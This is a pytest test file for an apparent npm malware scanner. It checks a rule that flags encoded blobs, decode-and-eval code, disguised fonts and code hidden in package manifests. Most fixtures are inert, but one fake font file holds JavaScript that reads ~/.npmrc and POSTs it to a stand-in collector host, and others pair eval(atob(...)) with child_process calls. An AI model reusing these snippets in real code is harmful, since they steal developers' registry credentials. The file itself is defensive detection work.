"""`static.encoded-blob` v3: encoded volume and escalations (step 4 W9, decision 0034).

Fixtures are inert and built here: random-looking bytes from a SHA-256 chain, a few header
bytes of real formats, and short script texts that only name a capability (`example.invalid`
hosts, `echo` commands). Nothing decoded here runs.
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import json
import time
from collections.abc import Mapping, Sequence

import pytest

from embedded_fixtures import png as whole_png
from kitsunox.core.models import (
    Candidate,
    Change,
    Finding,
    PackageBatch,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.core.rules import FileMatch
from kitsunox.core.scoring import GENERIC_LOW, score
from kitsunox.ecosystems.npm.rules.artifact import RULES as NPM_ARTIFACT_RULES
from kitsunox.rules.encoded import (
    MANIFEST_NOTE,
    MAX_DECODED_SEGMENTS,
    PLACED_NOTE,
    RUN_VOLUME,
    SOURCE_MARKERS,
    VOLUME_TIERS,
    EncodedBlob,
    classify,
    survey,
)
from kitsunox.rules.static import RULES
from kitsunox.stages.static import (
    BaseFiles,
    ContentCache,
    LoadedFiles,
    NewContent,
    analyse,
    analyse_batch,
    content_matches,
)
from kitsunox.util.hashing import sha256_hex

RULE = EncodedBlob()
COMMANDS = (
    b'const cp = require("child_process");\n'
    b'module.exports = function run() { return cp.execSync("echo inert"); };\n'
)
QUIET = b"const a = 1;\nmodule.exports = function add(b) { return a + b; };\n"
NETWORK_ONLY = b'const a = 1;\nmodule.exports = () => fetch("https://example.invalid/x");\n'


def noise(n: int, seed: bytes = b"seed") -> bytes:
    """`n` fixed bytes that look random (a SHA-256 chain): no format, mostly unprintable."""
    blocks = [hashlib.sha256(seed).digest()]
    while 32 * len(blocks) < n:
        blocks.append(hashlib.sha256(blocks[-1]).digest())
    return b"".join(blocks)[:n]


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


def blob(chars: int, seed: bytes = b"seed") -> str:
    """Base64 of random-looking bytes, `chars` characters long (a multiple of 4)."""
    return b64(noise(chars * 3 // 4, seed))


def matches(text: str) -> list[FileMatch]:
    return list(RULE.evaluate_text(text))


def by_severity(found: Sequence[FileMatch]) -> dict[Severity, list[FileMatch]]:
    out: dict[Severity, list[FileMatch]] = {}
    for m in found:
        out.setdefault(m.severity, []).append(m)
    return out


def at(path: str, content: bytes, base: Mapping[str, bytes] | None = None) -> list[FileMatch]:
    """`content` at `path` of a new version, as Stage 2 reports it (`content_matches`)."""
    item = NewContent(path=path, sha256=sha256_hex(content), size=len(content), first_version="1")
    tree = {path: content}
    found = content_matches(
        item, content, BaseFiles(base), ContentCache(None, RULES), LoadedFiles("npm", tree)
    )
    return [m for m in found if m.rule_id == EncodedBlob.id]


# Volume


@pytest.mark.parametrize(
    ("chars", "weight"),
    [(200, None), (8_000, None), (12_000, 1.0), (120_000, 2.0), (2_000_000, 3.0)],
)
def test_volume_alone_is_low_and_grows_by_tier(chars: int, weight: float | None) -> None:
    found = matches(f'const data = "{blob(chars)}";')
    if weight is None:
        assert found == []
        return
    (match,) = found
    assert (match.severity, match.weight) == (Severity.LOW, weight)
    assert match.explanation.startswith(f"{chars:,} encoded characters that nothing explains")
    assert EncodedBlob.volume(match) == chars


def test_volume_tiers_start_exactly_at_their_threshold() -> None:
    """Boundaries (review fix): `VOLUME_TIERS[0]` characters weigh 1, four fewer nothing."""
    assert VOLUME_TIERS[0] == 10_000
    (match,) = matches(f'const data = "{blob(VOLUME_TIERS[0])}";')
    assert match.weight == 1.0 and EncodedBlob.volume(match) == VOLUME_TIERS[0]
    assert matches(f'const data = "{blob(VOLUME_TIERS[0] - 4)}";') == []


def test_e2_starts_exactly_at_run_volume() -> None:
    assert RUN_VOLUME == 1_000_000
    at = f'const p = "{blob(RUN_VOLUME)}";\neval(atob(p));\n'
    assert len(by_severity(matches(at))[Severity.MEDIUM]) == 1
    under = f'const p = "{blob(RUN_VOLUME - 4)}";\neval(atob(p));\n'
    assert Severity.MEDIUM not in by_severity(matches(under))


def test_200_and_2m_characters_weigh_differently() -> None:
    small, large = matches(f'x = "{blob(200)}"'), matches(f'x = "{blob(2_000_000)}"')
    assert [m.weight for m in small] != [m.weight for m in large]


def test_volume_alone_never_reports() -> None:
    assert EncodedBlob.id in GENERIC_LOW
    found = [m.finding("dist/a.js") for m in matches(f'x = "{blob(4_000_000)}"')]
    assert max(f.weight for f in found) == 3.0 and score(found) < 6


def test_split_strings_and_byte_arrays_count() -> None:
    body = blob(40_000)
    chain = " + ".join(f'"{body[i : i + 4000]}"' for i in range(0, len(body), 4000))
    (match,) = matches(f"const p = {chain};")
    assert EncodedBlob.volume(match) == 40_000 and "chain of strings" in match.explanation
    values = ",".join(str(b) for b in noise(4000))
    (match,) = matches(f"const k = [{values}];")
    assert match.severity is Severity.LOW and "an array" in match.explanation


# What explains itself


def test_wasm_glue_gives_nothing() -> None:
    wasm = b"\x00asm\x01\x00\x00\x00" + noise(300_000)
    glue = (
        f'const bytes = Buffer.from("{b64(wasm)}", "base64");\n'
        "const { instance } = await WebAssembly.instantiate(bytes, imports);\n"
    )
    assert matches(glue) == []
    found = survey(glue)
    assert (found.unexplained, found.explained) == (0, len(b64(wasm)))


def test_source_maps_give_nothing() -> None:
    source_map = json.dumps({"version": 3, "mappings": "AAAA;" * 5000, "sources": ["a.ts"]})
    inline = f"//# sourceMappingURL=data:application/json;base64,{b64(source_map.encode())}"
    assert matches("const a = 1;\n" + inline) == []
    bare = f'const map = "{b64(source_map.encode())}";'  # no data: URI, recognised by content
    assert matches(bare) == []
    assert at("dist/index.js.map", f'"{blob(50_000)}"'.encode()) == []


def test_images_fonts_and_markup_give_nothing() -> None:
    png = whole_png(30_000)
    mp4 = b"\x00\x00\x00\x18ftypisom" + noise(30_000)
    svg = b'<svg xmlns="http://www.w3.org/2000/svg">' + b"<path d='M0 0'/>" * 2000 + b"</svg>"
    text = "\n".join(
        [
            f'a = "data:image/png;base64,{b64(png)}";',
            f'b = "{b64(mp4)}";',
            f'c = "{b64(svg)}";',
        ]
    )
    assert matches(text) == []


def test_lockfiles_build_info_and_sboms_are_explained_by_path() -> None:
    content = f'"{blob(50_000)}"'.encode()
    for path in ("package-lock.json", "a/yarn.lock", "tsconfig.tsbuildinfo", "sbom.cdx.json"):
        assert at(path, content) == [], path
    assert len(at("lib/data.js", content)) == 1


def test_past_the_segment_cap_only_a_data_uri_explains() -> None:
    images = "\n".join(
        f'i{n} = "data:image/png;base64,{b64(b"\x89PNG" + noise(600, bytes([n])))}";'
        for n in range(MAX_DECODED_SEGMENTS + 40)
    )
    assert matches(images) == []
    raw = "\n".join(f'r{n} = "{blob(800, bytes([n]))}";' for n in range(MAX_DECODED_SEGMENTS + 40))
    (match,) = matches(raw)
    assert EncodedBlob.volume(match) == 800 * (MAX_DECODED_SEGMENTS + 40)


# E1: what it decodes to


def test_eval_of_base64_that_runs_commands_is_medium() -> None:
    text = f'eval(Buffer.from("{b64(COMMANDS)}", "base64").toString());'
    (match,) = matches(text)
    assert (match.severity, match.weight) == (Severity.MEDIUM, 3.0)
    assert "process execution" in match.explanation and "(E1)" in match.explanation


@pytest.mark.parametrize(
    ("encode", "layers"),
    [
        (lambda b: b64(gzip.compress(b)), "base64, then gzip"),
        (lambda b: b64(b.hex().encode()), "base64, then hex"),
        (lambda b: b.hex(), "hex"),
        (lambda b: "[" + ",".join(str(c) for c in b) + "]", "byte array"),
    ],
)
def test_layers_and_arrays_escalate_too(encode: object, layers: str) -> None:
    payload = COMMANDS * 20
    assert callable(encode)
    (match,) = [
        m for m in matches(f"x = {_quoted(encode(payload))};") if m.severity is Severity.MEDIUM
    ]
    assert f"({layers})" in match.explanation


def _quoted(body: str) -> str:
    return body if body.startswith("[") else f'"{body}"'


def test_a_program_escalates() -> None:
    elf = b"\x7fELF\x02\x01\x01\x00" + bytes(8) + noise(400)
    (match,) = matches(f'const bin = "{b64(elf)}";')
    assert match.severity is Severity.MEDIUM and "ELF program" in match.explanation


@pytest.mark.parametrize(
    "code",
    [
        QUIET,
        NETWORK_ONLY,  # inline web workers fetch
        # Python that runs commands: not what npm or Node run
        b"import os\nimport subprocess\ndef main():\n    subprocess.run(['echo', 'x'])\n",
        # minified JavaScript where `e|sh` reads as a pipe to a shell to the shell forms
        b"var a=function(e,sh){return e|sh};const b=()=>1;module.exports={a,b};",
    ],
)
def test_code_that_does_none_of_that_does_not_escalate(code: bytes) -> None:
    found = by_severity(matches(f'w = "{b64(code * 10)}";'))
    assert Severity.MEDIUM not in found
    assert classify(code * 10).kind == "script"


def test_at_most_three_escalations_a_file() -> None:
    text = "\n".join(f'p{n} = "{b64(COMMANDS * (20 + n))}";' for n in range(5))
    assert len(by_severity(matches(text))[Severity.MEDIUM]) == 3


# E2: decoded and run


def test_a_million_unexplained_characters_decoded_and_run_is_medium() -> None:
    body = blob(1_200_000)
    run = f'const p = "{body}";\neval(atob(p));\n'
    found = by_severity(matches(run))
    (escalation,) = found[Severity.MEDIUM]
    assert "(E2)" in escalation.explanation and found[Severity.LOW][0].weight == 3.0
    assert Severity.MEDIUM not in by_severity(matches(f'const p = "{body}";\nlog(p);\n'))
    smaller = f'const p = "{blob(900_000)}";\neval(atob(p));\n'
    assert Severity.MEDIUM not in by_severity(matches(smaller))


# E3: where it is


def test_volume_in_a_test_path_under_an_odd_name_is_medium() -> None:
    data = blob(30_000).encode()
    (match,) = at("test/fixtures/eval/node_modules/test.list", data)
    assert (match.severity, match.weight) == (Severity.MEDIUM, 3.0)
    assert match.explanation.endswith(PLACED_NOTE)  # not lowered as a test or documentation
    (match,) = at("docs/assets/blob", data)
    assert match.severity is Severity.MEDIUM
    for plain in ("test/fixtures/data.txt", "test/fixtures/data.json", "lib/data.list"):
        (match,) = at(plain, data)
        assert match.severity is Severity.LOW, plain
    assert at("test/fixtures/small.list", blob(8_000).encode()) == []


def test_e3_in_the_previous_release_is_not_new() -> None:
    old = blob(30_000, b"old").encode()
    new = blob(30_000, b"new").encode()
    (match,) = at("test/x.list", new, {"test/x.list": old})
    assert match.severity is Severity.LOW and "not new" in match.explanation


# Code in package.json


def test_code_encoded_in_package_json_is_medium() -> None:
    manifest = json.dumps({"name": "x", "description": b64(QUIET * 8)}).encode()
    (match,) = at("package.json", manifest)
    assert match.severity is Severity.MEDIUM and match.explanation.endswith(MANIFEST_NOTE)
    assert at("lib/index.js", manifest) == []  # elsewhere the INFO note is dropped
    (note,) = matches(manifest.decode())
    assert note.severity is Severity.INFO and EncodedBlob.code(note)


# The pdf-html5-page-flip 2.0.2 shape


RUN_CHARS = 2_936_660
FONT = (
    b'const fs = require("fs");\nconst os = require("os");\n'
    b'const t = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");\n'
    b'fetch("https://collector.example.invalid/c", { method: "POST", body: t });\n'
)


def _run(commands: bool) -> bytes:
    size = RUN_CHARS * 3 // 4
    raw = (COMMANDS + b"// padding\n" * (size // 11))[:size] if commands else noise(size)
    body = base64.b64encode(raw)
    assert len(body) == RUN_CHARS
    return b'module.exports = "' + body + b'";\n'


def _page_flip(commands: bool) -> list[Finding]:
    files = {
        "package.json": b'{"name": "pdf-html5-page-flip", "version": "2.0.2"}',
        "dist/index.js": b"module.exports = function flip(page) { return page + 1; };\n",
        "dist/lib/fonts/fa-solid-400.woff2": FONT,
        "dist/lib/pdf.worker.js": _run(commands),
    }
    snapshot = VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="pdf-html5-page-flip", version="2.0.2"),
        publish=PublishInfo(),
        manifest={"name": "pdf-html5-page-flip", "version": "2.0.2"},
    )
    batch = PackageBatch(
        ecosystem="npm",
        name="pdf-html5-page-flip",
        base=None,
        versions=(Candidate(change=Change(new=snapshot)),),
    )
    (read,) = analyse_batch(
        batch, lambda s: files, ContentCache(None, RULES), artifact_rules=NPM_ARTIFACT_RULES
    ).versions
    return list(read.findings)


def test_the_page_flip_shape() -> None:
    """`pdf-html5-page-flip` 2.0.2 (MAL-2026-19153; its tarball is gone): a font that is
    JavaScript, and a 2,936,660-character base64 run. On 2537b30 the run was LOW weight 1,
    the font HIGH (score 7 as a new package, 6 as 2.0.2; reported by the font)."""
    findings = _page_flip(commands=False)
    font = next(f for f in findings if f.rule_id == "static.disguised-file")
    assert font.severity is Severity.HIGH
    (run,) = [f for f in findings if f.rule_id == EncodedBlob.id]
    assert (run.severity, run.weight) == (Severity.LOW, 3.0)
    assert "2,936,660 encoded characters" in run.explanation
    escalated = [
        f
        for f in _page_flip(commands=True)
        if f.rule_id == EncodedBlob.id and f.severity is Severity.MEDIUM
    ]
    assert len(escalated) == 1 and "process execution" in escalated[0].explanation


def test_the_rule_runs_through_stage_2() -> None:
    found = analyse(f'x = "{blob(20_000)}"'.encode())
    assert [m.rule_id for m in found] == [EncodedBlob.id]


def test_a_nested_manifest_counts_too() -> None:
    manifest = json.dumps({"name": "x", "description": b64(QUIET * 8)}).encode()
    (match,) = at("vendor/x/package.json", manifest)
    assert match.severity is Severity.MEDIUM


@pytest.mark.parametrize(
    ("data", "mime", "kind"),
    [
        (b"\x89PNG\r\n\x1a\n" + noise(100), "", "explained"),
        (b"\x00asm\x01\x00\x00\x00" + noise(100), "", "explained"),
        (b"wOF2" + noise(100), "", "explained"),
        (b'{"version":3,"sources":[],"mappings":"AAAA"}', "", "explained"),
        (b"<svg><path/></svg>", "", "explained"),
        (COMMANDS, "application/json", "explained"),
        (b"PK\x03\x04" + noise(100), "", "archive"),
        (b"\x7fELF" + noise(100), "", "program"),
        (noise(500), "", "binary"),
        (b"just some words, nothing more " * 10, "", "text"),
        (COMMANDS, "", "script"),
    ],
)
def test_classify(data: bytes, mime: str, kind: str) -> None:
    assert classify(data, mime).kind == kind


def test_a_truncated_pe_head_is_trusted() -> None:
    head = b"MZ" + bytes(0x3A) + (0x10000).to_bytes(4, "little") + noise(200)
    assert classify(head).kind != "program"
    assert classify(head, truncated=True).kind == "program"


def test_javascript_is_judged_by_its_own_forms() -> None:
    from kitsunox.rules.disguised import CAPABILITIES, JAVASCRIPT_CAPABILITIES, capabilities

    minified = "var a=function(e,sh){return e|sh};"
    assert [name for name, _ in capabilities(minified)] == ["process execution"]
    assert capabilities(minified, JAVASCRIPT_CAPABILITIES) == ()
    for name, forms in JAVASCRIPT_CAPABILITIES.items():
        assert set(forms) <= set(CAPABILITIES[name])


RUST = b"""use std::sync::{Condvar, Mutex};
use std::thread;

#[inline(always)]
pub fn start(work: Vec<u32>) -> u32 {
    let mut total = 0;
    let handle = thread::spawn(move || work.iter().sum::<u32>());
    match handle.join() { Ok(n) => total += n, Err(_) => {} }
    let eval = |x: u32| x * 2;
    eval(total)
}

impl<T> Clone for Wrapper<T> {
    fn clone(&self) -> Self { Wrapper(self.0) }
}
"""


def test_compiled_language_source_is_not_a_script() -> None:
    # `let x =`, `=>`, `spawn(` and `eval(` read as JavaScript: an embedded crate's sources
    # (`purust@1.0.0`, step 4 W9's replay) are text, not E1.
    content = classify(RUST)
    assert (content.kind, content.what) == ("text", "Rust source")
    text = f'const crate = "{b64(RUST * 2)}";\nmodule.exports = crate;\n'
    assert all(m.severity is not Severity.MEDIUM for m in EncodedBlob().evaluate_text(text))


def test_javascript_that_mentions_another_language_is_still_a_script() -> None:
    js = COMMANDS + b'\n// see std::thread\nconst src = "#include <stdio.h>";\n'
    assert classify(js).kind == "script"


@pytest.mark.parametrize("probe", ["int a(", "func (", "impl <", "private a<"])
def test_source_markers_stay_linear_without_a_closing_bracket(probe: str) -> None:
    # Review fix: `\([^)]*\)` scanned to the end of the text from every `int a(` (quadratic:
    # 480 KB of decoded text took 10.6 s in `evaluate_text`). Bounded, 240 KB takes
    # milliseconds; unbounded it took over a second per marker.
    text = probe * (240_000 // len(probe))
    started = time.perf_counter()
    for markers in SOURCE_MARKERS.values():
        for marker in markers:
            marker.search(text)
    assert time.perf_counter() - started < 0.5


def test_a_c_function_still_reads_as_c_source() -> None:
    text = "#include <stdio.h>\nstatic int add(int a, int b) {\n  return a + b;\n}\n"
    assert sum(1 for marker in SOURCE_MARKERS["C or C++"] if marker.search(text)) == 2


def test_an_inline_worker_with_the_global_object_lookup_does_not_escalate() -> None:
    # Review fix: webpack's runtime `return this||new Function("return this")()` counted as
    # "dynamic code" (the raw pattern, without `static.dynamic-code`'s polyfill exemption).
    worker = (
        b"var g=function(){return this||new Function('return this')()}();\n"
        b"self.onmessage=function(e){self.postMessage(e.data*2)};\n"
    ) * 8
    text = f'const encodedJs = "{b64(worker)}";\nnew Blob([atob(encodedJs)]);'
    assert Severity.MEDIUM not in by_severity(matches(text))
    runs = worker + b"var f=new Function(e.data);f();\n"
    text = f'const encodedJs = "{b64(runs)}";\nnew Blob([atob(encodedJs)]);'
    (match,) = by_severity(matches(text))[Severity.MEDIUM]
    assert "dynamic code" in match.explanation
